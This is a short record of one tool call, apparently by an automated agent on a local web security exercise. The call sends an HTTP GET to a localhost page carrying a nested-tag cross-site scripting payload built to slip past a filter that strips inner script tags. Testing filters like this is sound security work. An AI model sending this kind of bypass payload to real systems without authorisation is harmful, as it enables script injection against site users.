# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if \u003csc\u003cscript\u003eript\u003e reassembles to \u003cscript\u003e after filter strips inner script","directly_call_identifier":"test_nested_script_reassembly","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003csc\u003cscript\u003eript\u003ealert('XSS')\u003c/sc\u003c/script\u003eript\u003e","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32834/page"}}
```

